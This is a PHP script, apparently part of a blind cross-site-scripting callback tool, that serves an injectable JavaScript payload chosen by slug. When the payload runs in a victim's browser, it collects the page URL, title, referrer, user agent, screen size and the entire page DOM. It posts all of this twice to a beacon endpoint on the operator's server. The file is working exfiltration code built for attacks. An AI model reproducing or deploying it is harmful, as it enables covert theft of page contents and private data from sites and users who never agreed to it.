<?php
declare(strict_types=1);
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/lib/store.php';
require_once __DIR__ . '/lib/auth.php';

$slug = preg_replace('/[^a-z0-9]/', '', (string)($_GET['slug'] ?? ''));
$payload = null;
foreach (payloads_store()->all() as $p) {
    if (($p['slug'] ?? '') === $slug) {
        $payload = $p;
        break;
    }
}

header('Content-Type: application/javascript; charset=utf-8');
header('Cache-Control: no-store');

if (!$payload) {
    http_response_code(404);
    echo '// payload tidak ditemukan';
    exit;
}
$pid = json_encode((string)$payload['slug']);
?>
(function () {
  var self = document.currentScript ? document.currentScript.src : window.location.href;
  var BEACON = new URL('beacon.php', self).href;

  function collect() {
    var data = {
      pid: <?= $pid ?>,
      url: location.href,
      title: document.title,
      referer: document.referrer,
      ua: navigator.userAgent,
      dom: document.documentElement.outerHTML,
      screen: screen.width + 'x' + screen.height
    };
    fetch(BEACON, {
      method: 'POST',
      headers: { 'Content-Type': 'text/plain;charset=UTF-8' },
      body: JSON.stringify(data),
      keepalive: true
    }).catch(function () {});
  }

  collect();
  setTimeout(collect, 1500);
})();